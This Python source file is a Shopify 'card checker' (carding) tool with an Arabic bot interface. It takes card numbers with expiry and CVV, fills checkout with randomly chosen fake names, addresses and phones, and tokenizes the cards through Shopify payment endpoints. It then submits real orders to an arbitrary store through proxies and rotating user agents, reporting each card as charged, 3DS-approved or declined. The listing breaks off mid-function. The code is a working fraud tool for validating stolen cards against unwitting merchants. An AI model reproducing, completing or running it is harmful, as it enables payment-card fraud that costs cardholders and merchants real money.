import asyncio
from random import Random, random
import random
from time import time
from wsgiref import headers
from fake_useragent import UserAgent
import httpx
from bs4 import BeautifulSoup
import re
import json
import html
from urllib.parse import urlparse
import sys


try:
    sys.stdout.reconfigure(encoding='utf-8')
except AttributeError:
    pass 

def find_between(s, start, end):
    try:
        if start in s and end in s:
            return (s.split(start))[1].split(end)[0]
        return ""
    except:
        return ""

class ShopifyAuto:
    def __init__(self):
        self.user_agent = UserAgent().random
        self.last_price = None
    
    async def tokenize_card(self, session, cc, mon, year, cvv, first, last):
        """Tokenize card via Shopify Deposit Vault"""
        try:
            url = "https://deposit.us.shopifycs.com/sessions"
            payload = {
                "credit_card": {
                    "number": str(cc).replace(" ", ""),
                    "name": f"{first} {last}",
                    "month": int(mon),
                    "year": int(year),
                    "verification_value": str(cvv)
                }
            }
            headers = {
                'Content-Type': 'application/json',
                'Accept': 'application/json',
                'Origin': 'https://checkout.shopifycs.com',
                'User-Agent': self.user_agent
            }
            r = await session.post(url, json=payload, headers=headers)
            if r.status_code == 200:
                return r.json().get('id')
            else:
                print(f"❌ Failed to tokenize card: {r.text}")
                return None
        except Exception as e:
            print(f"❌ Tokenization error: {e}")
            return None

    async def get_random_info(self):
        """Get random user info with VALID addresses"""
        us_addresses = [
            {"add1": "123 Main St", "city": "Portland", "state": "Maine", "state_short": "ME", "zip": "04101"},
            {"add1": "456 Oak Ave", "city": "Portland", "state": "Maine", "state_short": "ME", "zip": "04102"},
            {"add1": "789 Pine Rd", "city": "Portland", "state": "Maine", "state_short": "ME", "zip": "04103"},
            {"add1": "321 Elm St", "city": "Bangor", "state": "Maine", "state_short": "ME", "zip": "04401"},
            {"add1": "654 Maple Dr", "city": "Lewiston", "state": "Maine", "state_short": "ME", "zip": "04240"}
        ]
        
        address = random.choice(us_addresses)
        first_name = random.choice(["John", "Emily", "Alex", "Sarah", "Michael", "Jessica", "David", "Lisa"])
        last_name = random.choice(["Smith", "Johnson", "Williams", "Brown", "Garcia", "Miller", "Davis"])
        email = f"{first_name.lower()}.{last_name.lower()}{random.randint(1, 999)}@gmail.com"
        
        valid_phones = [
            "2025550199", "3105551234", "4155559876", "6175550123",
            "9718081573", "2125559999", "7735551212", "4085556789"
        ]
        phone = random.choice(valid_phones)
        
        return {
            "fname": first_name,
            "lname": last_name,
            "email": email,
            "phone": phone,
            "add1": address["add1"],
            "city": address["city"],
            "state": address["state"],
            "state_short": address["state_short"],
            "zip": address["zip"]
        }

async def main():
    async with httpx.AsyncClient(follow_redirects=True, timeout=30.0) as session:
        try:
            site = input('enter the shopify site url (e.g., https://site.com): ').strip().rstrip('/')
            site_url = site 
            
            card_input = input('enter card number (cc|mm|yy|cvv): ').strip()
            try:
                cc, mon, year, cvv = card_input.split('|')
            except ValueError:
                print("❌ Invalid card format. Using placeholders.")
                cc, mon, year, cvv = "0000000000000000", "01", "25", "123"
            
            shop = ShopifyAuto()
            
            product_header = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.6',
                'user-agent': shop.user_agent,
            }

            print("visiting the product page to get the variant id and cookies")
            try:
                product_response = await session.get(site + '/products.json', headers=product_header)
                products_data = product_response.json()
                product = products_data['products'][0]
                product_id = product['id']
                product_handle = product['handle']
                variant_id = product['variants'][0]['id']
                price = product['variants'][0]['price']
                
                print(f" ✅ Product: {product['title']}")
                print(f" ✅ Product ID: {product_id}")
                print(f" ✅ Variant ID: {variant_id}")
                print(f" ✅ Price: ${price}")
            except Exception as e:
                print(f"❌ Failed to fetch product info: {e}")
                return

            print("\n Visiting product page to get cookies...")
            product_page_response = await session.get(f"{site}/products/{product_handle}", headers=product_header)
            print(f"   Status: {product_page_response.status_code}")

            product_header.update({'user-agent': UserAgent().random}) 

            await session.get(site + '/cart.js', headers=product_header)

            add_data = {
                'id': str(variant_id),
                'quantity': '1',
                'form_type': 'product',
            }

            print("\n Adding item to cart...")
            response = await session.post(site + '/cart/add.js', headers=product_header, data=add_data)
            print(f"   Response Status: {response.status_code}")
            
            if response.status_code == 200:
                print("   ✅ Item added to cart!")
                
                cart_response = await session.get(f"{site}/cart.js", headers=product_header)
                cart_data = cart_response.json()
                token = cart_data['token']
                print(f"   Cart token: {token}")
                print(f"   Items in cart: {cart_data['item_count']}")
                
                print ('now you will be redirected to the checkout page, wait.....')
                
                checkout_headers = {
                    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                    'content-type': 'application/x-www-form-urlencoded',
                    'origin': site,
                    'referer': f"{site}/cart",
                    'upgrade-insecure-requests': '1',
                    'user-agent': product_header['user-agent'],
                }
                
                await session.get(f"{site}/checkout", headers=checkout_headers) 
                
                checkout_data = {
                    'checkout': '',  
                    'updates[]': '1', 
                }
                
                checkout_response = await session.post(f"{site}/cart", headers=checkout_headers, data=checkout_data)
                
                print(f"   Final URL after redirect: {checkout_response.url}")

                response_text2 = checkout_response.text

                x_checkout_one_session_token = re.search(
                    r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"', 
                    response_text2
                )

                session_token = None
                if x_checkout_one_session_token:
                    session_token = x_checkout_one_session_token.group(1)
                    print(f" ✅Full session token length: {len(session_token)}")
                    print(f" ✅Session token: {session_token}")

                queue_token = find_between(response_text2, 'queueToken&quot;:&quot;', '&quot;')
                print(f" ✅queue_token={queue_token}")
                stable_id = find_between(response_text2, 'stableId&quot;:&quot;', '&quot;')
                print(f" ✅stable_id={stable_id}")
                paymentMethodIdentifier = find_between(response_text2, 'paymentMethodIdentifier&quot;:&quot;', '&quot;')
                print(f" ✅paymentMethodIdentifier={paymentMethodIdentifier}")

                await asyncio.sleep(1)

                print("\n STEP 5: Creating payment session...")
                random_info = await shop.get_random_info()
                fname = random_info["fname"]
                lname = random_info["lname"]
                email = random_info["email"]
                phone = random_info["phone"]
                add1 = random_info["add1"]
                city = random_info["city"]
                state_short = random_info["state_short"]
                zip_code = str(random_info["zip"])

                print(f" Using address: {add1}, {city}, {state_short} {zip_code}")
                print(f" Using phone: {phone}")

                session_endpoints = [
                    "https://deposit.us.shopifycs.com/sessions",
                    "https://checkout.pci.shopifyinc.com/sessions",
                    "https://checkout.shopifycs.com/sessions"
                ]
                        
                session_created = False
                sessionid = None
                        
                for endpoint in session_endpoints:
                    try:
                        print(f" Trying payment session endpoint: {endpoint}")
                        headers = {
                            'authority': urlparse(endpoint).netloc,
                            'accept': 'application/json',
                            'content-type': 'application/json',
                            'origin': 'https://checkout.shopifycs.com',
                            'referer': 'https://checkout.shopifycs.com/',
                            'user-agent': shop.user_agent,
                        }

                        json_data = {  
                            'credit_card': {
                                'number': cc,
                                'month': mon,
                                'year': year,
                                'verification_value': cvv,
                                'name': fname + ' ' + lname,
                            },
                            'payment_session_scope': urlparse(site_url).netloc,
                        }

                        session_response = await session.post(endpoint, headers=headers, json=json_data)
                        print(f" Payment Session Response Status from {endpoint}: {session_response.status_code}")
                                
                        if session_response.status_code == 200:
                            session_data = session_response.json()
                            if "id" in session_data:
                                sessionid = session_data["id"]
                                session_created = True
                                print(f"✅ Payment session created at {endpoint}: {sessionid}")
                                break
                        else:
                            print(f"⚠️ {endpoint} returned {session_response.status_code}")
                    except Exception as e:
                        print(f"⚠️ Error trying {endpoint}: {e}")

                if session_created:
                    await asyncio.sleep(1)
                    print("\n Submitting GraphQL payment...")
                    
                    graphql_url = f"{site_url}/checkouts/unstable/graphql"
                    
                    graphql_headers = {
                        'authority': urlparse(site_url).netloc,
                        'accept': 'application/json',
                        'accept-language': 'en-US,en;q=0.9',
                        'content-type': 'application/json',
                        'origin': site_url,
                        'referer': f"{site_url}/",
                        'user-agent': shop.user_agent,
                        'x-checkout-one-session-token': session_token,
                        'x-checkout-web-deploy-stage': 'production',
                        'x-checkout-web-server-handling': 'fast',
                        'x-checkout-web-source-id': token,
                    }

                    random_page_id = f"{random.randint(10000000, 99999999):08x}-{random.randint(1000, 9999):04X}-{random.randint(1000, 9999):04X}-{random.randint(1000, 9999):04X}-{random.randint(100000000000, 999999999999):012X}"

                if session_created:
                    await asyncio.sleep(1)
                    
                    graphql_url = f"{site_url}/checkouts/unstable/graphql"
                    

                    tokens = {
                        'x_checkout_one_session_token': session_token,
                        'queue_token': queue_token,
                        'stable_id': stable_id,
                        'paymentMethodIdentifier': paymentMethodIdentifier
                    }


                    for attempt in range(2):
                        print(f"\n Submitting GraphQL payment (Attempt {attempt + 1})...")
                        
                        graphql_headers = {
                            'authority': urlparse(site_url).netloc,
                            'accept': 'application/json',
                            'accept-language': 'en-US,en;q=0.9',
                            'content-type': 'application/json',
                            'origin': site_url,
                            'referer': f"{site_url}/",
                            'user-agent': shop.user_agent,
                            'x-checkout-one-session-token': session_token,
                            'x-checkout-web-deploy-stage': 'production',
                            'x-checkout-web-server-handling': 'fast',
                            'x-checkout-web-source-id': token,
                        }

                        random_page_id = f"{random.randint(10000000, 99999999):08x}-{random.randint(1000, 9999):04X}-{random.randint(1000, 9999):04X}-{random.randint(1000, 9999):04X}-{random.randint(100000000000, 999999999999):012X}"

                        graphql_payload = {
                            'query': 'mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl queueToken __typename}...on CheckpointDenied{redirectUrl __typename}...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}',
                            'variables': {
                                'input': {
                                    'checkpointData': None,
                                    'sessionInput': {
                                        'sessionToken': session_token,
                                    },
                                    'queueToken': queue_token,
                                    'discounts': {
                                        'lines': [],
                                        'acceptUnexpectedDiscounts': True,
                                    },
                                    'delivery': {
                                        'deliveryLines': [
                                            {
                                                'selectedDeliveryStrategy': {
                                                    'deliveryStrategyMatchingConditions': {
                                                        'estimatedTimeInTransit': {'any': True},
                                                        'shipments': {'any': True},
                                                    },
                                                    'options': {},
                                                },
                                                'targetMerchandiseLines': {
                                                    'lines': [{'stableId': stable_id}],
                                                },
                                                'destination': {
                                                    'streetAddress': {
                                                        'address1': add1,
                                                        'address2': '',
                                                        'city': city,
                                                        'countryCode': 'US',
                                                        'postalCode': zip_code,
                                                        'company': '',
                                                        'firstName': fname,
                                                        'lastName': lname,
                                                        'zoneCode': state_short,
                                                        'phone': phone,
                                                    },
                                                },
                                                'deliveryMethodTypes': ['SHIPPING'],
                                                'expectedTotalPrice': {'any': True},
                                                'destinationChanged': True,
                                            },
                                        ],
                                        'noDeliveryRequired': [],
                                        'useProgressiveRates': False,
                                        'prefetchShippingRatesStrategy': None,
                                    },
                                    'merchandise': {
                                        'merchandiseLines': [
                                            {
                                                'stableId': stable_id,
                                                'merchandise': {
                                                    'productVariantReference': {
                                                        'id': f'gid://shopify/ProductVariantMerchandise/{variant_id}',
                                                        'variantId': f'gid://shopify/ProductVariant/{variant_id}',
                                                        'properties': [],
                                                        'sellingPlanId': None,
                                                        'sellingPlanDigest': None,
                                                    },
                                                },
                                                'quantity': {'items': {'value': 1}},
                                                'expectedTotalPrice': {'any': True},
                                                'lineComponentsSource': None,
                                                'lineComponents': [],
                                            },
                                        ],
                                    },
                                    'payment': {
                                        'totalAmount': {'any': True},
                                        'paymentLines': [
                                            {
                                                'paymentMethod': {
                                                    'directPaymentMethod': {
                                                        'paymentMethodIdentifier': paymentMethodIdentifier,
                                                        'sessionId': sessionid,
                                                        'billingAddress': {
                                                            'streetAddress': {
                                                                'address1': add1,
                                                                'address2': '',
                                                                'city': city,
                                                                'countryCode': 'US',
                                                                'postalCode': zip_code,
                                                                'company': '',
                                                                'firstName': fname,
                                                                'lastName': lname,
                                                                'zoneCode': state_short,
                                                                'phone': phone,
                                                            },
                                                        },
                                                        'cardSource': None,
                                                    },
                                                },
                                                'amount': {'any': True},
                                                'dueAt': None,
                                            },
                                        ],
                                        'billingAddress': {
                                            'streetAddress': {
                                                'address1': add1,
                                                'address2': '',
                                                'city': city,
                                                'countryCode': 'US',
                                                'postalCode': zip_code,
                                                'company': '',
                                                'firstName': fname,
                                                'lastName': lname,
                                                'zoneCode': state_short,
                                                'phone': phone,
                                            },
                                        },
                                    },
                                    'buyerIdentity': {
                                        'buyerIdentity': {
                                            'presentmentCurrency': 'USD',
                                            'countryCode': 'US',
                                        },
                                        'contactInfoV2': {
                                            'emailOrSms': {
                                                'value': email,
                                                'emailOrSmsChanged': False,
                                            },
                                        },
                                        'marketingConsent': [{'email': {'value': email}}],
                                        'shopPayOptInPhone': {'countryCode': 'US'},
                                    },
                                    'tip': {'tipLines': []},
                                    'taxes': {
                                        'proposedAllocations': None,
                                        'proposedTotalAmount': {'value': {'amount': '0', 'currencyCode': 'USD'}},
                                        'proposedTotalIncludedAmount': None,
                                        'proposedMixedStateTotalAmount': None,
                                        'proposedExemptions': [],
                                    },
                                    'note': {'message': None, 'customAttributes': []},
                                    'localizationExtension': {'fields': []},
                                    'nonNegotiableTerms': None,
                                    'scriptFingerprint': {
                                        'signature': None,
                                        'signatureUuid': None,
                                        'lineItemScriptChanges': [],
                                        'paymentScriptChanges': [],
                                        'shippingScriptChanges': [],
                                    },
                                    'optionalDuties': {'buyerRefusesDuties': False},
                                },
                                'attemptToken': f'{token}-{random.random()}',
                                'metafields': [],
                                'analytics': {
                                    'requestUrl': f'{site_url}/checkouts/cn/{token}',
                                    'pageId': random_page_id,
                                },
                            },
                            'operationName': 'SubmitForCompletion',
                        }

                        graphql_response = await session.post(graphql_url, headers=graphql_headers, json=graphql_payload)
                        print(f" ✅GraphQL Response Status: {graphql_response.status_code}")
                        
                        if graphql_response.status_code == 200:
                            result_data = graphql_response.json()
                            print(f"✅ GraphQL Response: {json.dumps(result_data, indent=2)[:1000]}...")
                            
                            receipt_id = None
                            error_codes = []
                            
                            completion = result_data.get('data', {}).get('submitForCompletion', {})
                            
                            if completion.get('receipt'):
                                receipt_id = completion['receipt'].get('id')
                                print(f"✅ Receipt ID extracted: {receipt_id}")
                            
                            if completion.get('__typename') == 'Throttled':
                                print(" Throttled response detected - payment is being processed...")
                            
                            if completion.get('errors'):
                                errors = completion['errors']
                                error_codes = [e.get('code') for e in errors if 'code' in e]
                                print(f"⚠️ Errors returned: {error_codes}")
                                

                                soft_errors = ['TAX_NEW_TAX_MUST_BE_ACCEPTED', 'WAITING_PENDING_TERMS']
                                

                                only_soft_errors = all(code in soft_errors for code in error_codes)
                                if only_soft_errors and attempt == 0:
                                    print(" Soft errors detected (Tax/Terms), retrying submission...")
                                    await asyncio.sleep(2)
                                    continue
                                
                                non_soft_errors = [code for code in error_codes if code not in soft_errors]
                                if non_soft_errors:
                                    print(f"❌ Payment Rejected: {', '.join(non_soft_errors)}")
                                    return
                            
                            if completion.get('reason'):
                                print(f"❌ Payment Failed: {completion['reason']}")
                                return
                            
                            if receipt_id:
                                print(f"\n Polling for receipt status...")
                                poll_payload = {
                                    'query': 'query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}',
                                    'variables': {
                                        'receiptId': receipt_id,
                                        'sessionToken': session_token,
                                    },
                                    'operationName': 'PollForReceipt'
                                }
                                
                                for poll_attempt in range(10):
                                    await asyncio.sleep(3)
                                    print(f"Poll attempt {poll_attempt + 1}/10...")
                                    poll_response = await session.post(graphql_url, headers=graphql_headers, json=poll_payload)
                                    if poll_response.status_code == 200:
                                        poll_data = poll_response.json()
                                        receipt = poll_data.get('data', {}).get('receipt', {})
                                        
                                        if receipt.get('__typename') == 'ProcessedReceipt' or 'orderIdentity' in receipt:
                                            order_id = receipt.get('orderIdentity', {}).get('id', 'N/A')
                                            print(f"✅ CARD CHARGED! 💰🔥 Order ID: {order_id}")
                                            return
                                        elif receipt.get('__typename') == 'ActionRequiredReceipt':
                                            print(f"✅ Card APPROVED! ✅ (Action required - 3D Secure)")
                                            print(f"📡 Full 3DS Response: {json.dumps(poll_data, indent=2)}")
                                            return
                                        elif receipt.get('__typename') == 'FailedReceipt':
                                            print(f"❌ Card DECLINED")
                                            print(f"📡 Full Decline Response: {json.dumps(poll_data, indent=2)}")
                                            return
                                        else:
                                            print(f"📡 Poll response (Typename: {receipt.get('__typename')}): {json.dumps(poll_data, indent=2)}")
                                break

                        else:
                            print(f"⚠️ GraphQL submission failed: {graphql_response.status_code}")
                            if attempt == 0:
                                await asyncio.sleep(2)
                                continue
                            return
                    
                    print("\n🔍 STEP 8: Checking final result...")
                    checkout_url_final = f"{site_url}/checkout?from_processing_page=1&validate=true"
                    final_response = await session.get(checkout_url_final)
                    final_url = str(final_response.url)
                    print(f"📍 Final URL: {final_url}")
                    
                    if "/thank" in final_url.lower() or "/orders/" in final_url:
                        print(f"✅ CARD CHARGED! Payment Successful! 💰")
                    else:
                        print(f"⚠️ Unknown Status - Manual check needed: {final_url}")

        except Exception as e:
            print(f"❌ An error occurred in main: {e}")

        except Exception as e:
            print(f"❌ An error occurred in main: {e}")


# ═══════════════════════════════════════════════════════════════
# واجهة البوت — مدمجة (لا تحتاج engine_api.py)
# ═══════════════════════════════════════════════════════════════

CREDIT = "Eng Obeida Hamdan © 2024"


# ترجمة أخطاء Shopify إلى العربية
SHOPIFY_ERRORS_AR = {
    "MERCHANDISE_OUT_OF_STOCK": "المنتج نفد من المخزون",
    "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE": "لا يوجد شحن متاح لهذا العنوان",
    "PAYMENTS_METHOD": "طريقة الدفع غير متاحة لهذا المتجر",
    "REQUIRED_ARTIFACTS_UNAVAILABLE": "متطلبات الدفع ناقصة (بوابة الدفع غير مهيأة)",
    "TAX_NEW_TAX_MUST_BE_ACCEPTED": "يجب قبول الضريبة الجديدة",
    "WAITING_PENDING_TERMS": "بانتظار قبول الشروط",
    "CARD_DECLINED": "البطاقة مرفوضة",
    "INSUFFICIENT_FUNDS": "رصيد غير كافٍ",
    "INCORRECT_NUMBER": "رقم البطاقة غير صحيح",
    "INVALID_CVC": "رمز CVV غير صحيح",
    "EXPIRED_CARD": "البطاقة منتهية الصلاحية",
    "CARD_EXPIRED": "البطاقة منتهية الصلاحية",
    "PROCESSING_ERROR": "خطأ في معالجة الدفع",
    "GENERIC_DECLINE": "البطاقة مرفوضة من البنك",
    "FRAUD_SUSPECTED": "اشتباه احتيال — البطاقة مرفوضة",
    "3D_SECURE_REQUIRED": "البطاقة تحتاج تحقق 3D Secure",
    "AUTHENTICATION_REQUIRED": "مطلوب تحقق إضافي (3DS)",
}

HTTP_ERRORS_AR = {
    400: "طلب غير صالح (400)",
    401: "غير مصرح (401)",
    403: "محظور — البروكسي محظور من الموقع (403)",
    404: "غير موجود — الموقع ليس Shopify (404)",
    405: "طريقة غير مسموحة (405)",
    408: "انتهت مهلة الطلب (408)",
    429: "الموقع يحظر الطلبات الكثيرة (429 Too Many Requests)",
    500: "خطأ داخلي في الموقع (500)",
    502: "بوابة خاطئة (502)",
    503: "الخدمة غير متاحة (503)",
    504: "انتهت مهلة البوابة (504)",
}

NETWORK_ERRORS_AR = {
    "TimeoutException": "انتهت مهلة الاتصال",
    "ConnectError": "فشل الاتصال بالموقع",
    "ProxyError": "خطأ في البروكسي",
    "ReadError": "فشل قراءة البيانات",
    "RemoteProtocolError": "خطأ في بروتوكول الاتصال",
    "ConnectTimeout": "انتهت مهلة الاتصال",
    "ReadTimeout": "انتهت مهلة القراءة",
    "PoolTimeout": "انتهت مهلة انتظار الاتصال",
    "UnsupportedProtocol": "بروتوكول غير مدعوم (ثبّت httpx[socks])",
}


def translate_error(code_or_msg: str) -> str:
    if not code_or_msg:
        return "خطأ غير معروف"
    s = str(code_or_msg)
    for key, ar in SHOPIFY_ERRORS_AR.items():
        if key in s.upper():
            return ar
    for key, ar in NETWORK_ERRORS_AR.items():
        if key in s:
            return ar
    if any("\u0600" <= ch <= "\u06FF" for ch in s):
        return s
    return s


def translate_http(code: int) -> str:
    return HTTP_ERRORS_AR.get(code, f"الموقع أرجع HTTP {code}")


def mask(card: str) -> str:
    """4242424242424242 → 4242****4242"""
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


def parse_card(raw):
    """يقبل كل التنسيقات ويرجع tuple (num, mm, yy, cvv) أو None."""
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None

    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None

    num, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]

    num = re.sub(r"\D", "", num)
    if not num.isdigit() or not 13 <= len(num) <= 19:
        return None

    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"

    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None

    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None

    return (num, mm, yy, cvv)


class ShopifyChecker:
    """واجهة موحدة تُرجع dict: {status, card, message, price, order, elapsed, proxy}."""

    async def check(self, site, cc, mm, yy, cvv, mode="charge", proxy=None, log=None):
        import io
        import contextlib

        t0 = time()
        card_masked = mask(cc)
        result = {
            "status": "ERROR",
            "card": card_masked,
            "message": "",
            "price": None,
            "order": None,
            "elapsed": 0,
            "proxy": proxy or "-",
            "site": site,
        }

        buf = io.StringIO()
        try:
            site_clean = site.rstrip("/")
            if not site_clean.startswith("http"):
                site_clean = "https://" + site_clean

            client_kwargs = dict(follow_redirects=True, timeout=30.0, verify=False)
            if proxy:
                client_kwargs["proxy"] = proxy

            async with httpx.AsyncClient(**client_kwargs) as session:
                with contextlib.redirect_stdout(buf):
                    out = await self._run_shopify(
                        session, site_clean, cc, mm, yy, cvv)

            output = buf.getvalue()
            if log and output:
                for line in output.splitlines()[-8:]:
                    try:
                        log(line.strip())
                    except Exception:
                        pass

            result.update(out)
            result["elapsed"] = int(time() - t0)
            return result

        except httpx.TimeoutException:
            result["message"] = "انتهت مهلة الاتصال بالموقع"
        except httpx.ConnectError:
            result["message"] = "فشل الاتصال بالموقع"
        except httpx.ProxyError:
            result["message"] = "خطأ في البروكسي — جرّب بروكسي آخر"
        except httpx.UnsupportedProtocol:
            result["message"] = "بروتوكول غير مدعوم (ثبّت httpx[socks])"
        except Exception as e:
            result["message"] = f"خطأ غير متوقع: {type(e).__name__}"

        result["elapsed"] = int(time() - t0)
        return result

    async def _run_shopify(self, session, site_url, cc, mon, year, cvv):
        shop = ShopifyAuto()
        result = {"status": "ERROR", "message": "", "price": None, "order": None}

        # 1) جلب المنتج
        product_header = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.6',
            'user-agent': shop.user_agent,
        }
        try:
            product_response = await session.get(site_url + '/products.json',
                                                 headers=product_header)
        except httpx.TimeoutException:
            result["message"] = "انتهت مهلة الاتصال بالموقع"
            return result
        except httpx.ConnectError:
            result["message"] = "فشل الاتصال بالموقع"
            return result
        except Exception as e:
            result["message"] = f"خطأ في الاتصال: {type(e).__name__}"
            return result

        code = product_response.status_code
        if code != 200:
            result["message"] = translate_http(code)
            return result

        ct = product_response.headers.get("content-type", "").lower()
        body_start = product_response.text[:200].lower().strip()
        if ("json" not in ct) or body_start.startswith("<!doctype") or body_start.startswith("<html"):
            result["message"] = "الموقع يرجع HTML بدل JSON (محظور أو ليس Shopify)"
            return result

        try:
            products_data = product_response.json()
        except Exception:
            result["message"] = "فشل تحليل JSON من /products.json"
            return result

        products_list = products_data.get("products") or []
        if not products_list:
            result["message"] = "لا توجد منتجات في المتجر"
            return result

        try:
            product = products_list[0]
            variant_id = product['variants'][0]['id']
            product_handle = product['handle']
            price = product['variants'][0]['price']
            available = product['variants'][0].get('available', True)
            result["price"] = f"${price}"
        except (KeyError, IndexError):
            result["message"] = "بنية منتج غير متوقعة"
            return result

        if not available:
            result["message"] = "المنتج نفد من المخزون — اختر متجراً آخر"
            return result

        # 2) زيارة صفحة المنتج
        try:
            await session.get(f"{site_url}/products/{product_handle}",
                              headers=product_header)
            product_header.update({'user-agent': UserAgent().random})
            await session.get(site_url + '/cart.js', headers=product_header)
        except Exception:
            pass

        # 3) إضافة للسلة
        add_data = {'id': str(variant_id), 'quantity': '1', 'form_type': 'product'}
        try:
            response = await session.post(site_url + '/cart/add.js',
                                          headers=product_header, data=add_data)
        except Exception as e:
            result["message"] = f"فشل الإضافة للسلة: {type(e).__name__}"
            return result

        if response.status_code != 200:
            result["message"] = f"فشل الإضافة للسلة: {translate_http(response.status_code)}"
            return result

        # 4) token + checkout
        try:
            cart_response = await session.get(f"{site_url}/cart.js",
                                              headers=product_header)
            token = cart_response.json()['token']
        except Exception:
            result["message"] = "فشل جلب token السلة"
            return result

        checkout_headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': site_url,
            'referer': f"{site_url}/cart",
            'upgrade-insecure-requests': '1',
            'user-agent': product_header['user-agent'],
        }
        try:
            await session.get(f"{site_url}/checkout", headers=checkout_headers)
            checkout_response = await session.post(
                f"{site_url}/cart", headers=checkout_headers,
                data={'checkout': '', 'updates[]': '1'})
            response_text2 = checkout_response.text
        except Exception as e:
            result["message"] = f"فشل الوصول لصفحة checkout: {type(e).__name__}"
            return result

        # 5) tokens
        st = re.search(
            r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"',
            response_text2)
        session_token = st.group(1) if st else None
        queue_token = find_between(response_text2, 'queueToken&quot;:&quot;', '&quot;')
        stable_id = find_between(response_text2, 'stableId&quot;:&quot;', '&quot;')
        payment_id = find_between(response_text2,
                                  'paymentMethodIdentifier&quot;:&quot;', '&quot;')

        if not session_token:
            result["message"] = "لم يتم استخراج session token من checkout"
            return result
        if not queue_token:
            result["message"] = "لم يتم استخراج queue token من checkout"
            return result
        if not stable_id:
            result["message"] = "لم يتم استخراج stable_id من checkout"
            return result
        if not payment_id:
            result["message"] = "المتجر لا يدعم الدفع المباشر (بوابة الدفع غير مهيأة)"
            return result

        # 6) جلسة الدفع
        info = await shop.get_random_info()
        fname, lname = info["fname"], info["lname"]
        email, phone = info["email"], info["phone"]
        add1, city = info["add1"], info["city"]
        state_short, zip_code = info["state_short"], str(info["zip"])

        endpoints = [
            "https://deposit.us.shopifycs.com/sessions",
            "https://checkout.pci.shopifyinc.com/sessions",
            "https://checkout.shopifycs.com/sessions",
        ]
        sessionid = None
        for ep in endpoints:
            try:
                h = {
                    'accept': 'application/json',
                    'content-type': 'application/json',
                    'origin': 'https://checkout.shopifycs.com',
                    'referer': 'https://checkout.shopifycs.com/',
                    'user-agent': shop.user_agent,
                }
                jd = {
                    'credit_card': {
                        'number': cc, 'month': mon, 'year': year,
                        'verification_value': cvv,
                        'name': fname + ' ' + lname,
                    },
                    'payment_session_scope': urlparse(site_url).netloc,
                }
                sr = await session.post(ep, headers=h, json=jd)
                if sr.status_code == 200 and "id" in sr.json():
                    sessionid = sr.json()["id"]
                    break
            except Exception:
                continue

        if not sessionid:
            result["message"] = "فشل إنشاء جلسة الدفع (Shopify CS غير متاح)"
            return result

        # 7) GraphQL submit
        graphql_url = f"{site_url}/checkouts/unstable/graphql"
        graphql_headers = {
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/json',
            'origin': site_url,
            'referer': f"{site_url}/",
            'user-agent': shop.user_agent,
            'x-checkout-one-session-token': session_token,
            'x-checkout-web-deploy-stage': 'production',
            'x-checkout-web-server-handling': 'fast',
            'x-checkout-web-source-id': token,
        }

        for attempt in range(2):
            rpid = (f"{random.randint(10000000, 99999999):08x}-"
                    f"{random.randint(1000, 9999):04X}-"
                    f"{random.randint(1000, 9999):04X}-"
                    f"{random.randint(1000, 9999):04X}-"
                    f"{random.randint(100000000000, 999999999999):012X}")

            payload = self._build_submit_payload(
                session_token, queue_token, stable_id, payment_id,
                add1, city, state_short, zip_code, fname, lname, phone, email,
                variant_id, token, rpid, site_url, sessionid)

            try:
                gr = await session.post(graphql_url, headers=graphql_headers,
                                        json=payload)
                if gr.status_code != 200:
                    if attempt == 0:
                        await asyncio.sleep(2)
                        continue
                    result["message"] = f"GraphQL: {translate_http(gr.status_code)}"
                    return result

                data = gr.json()
                completion = data.get('data', {}).get('submitForCompletion', {})
                receipt_id = (completion.get('receipt') or {}).get('id')

                if completion.get('errors'):
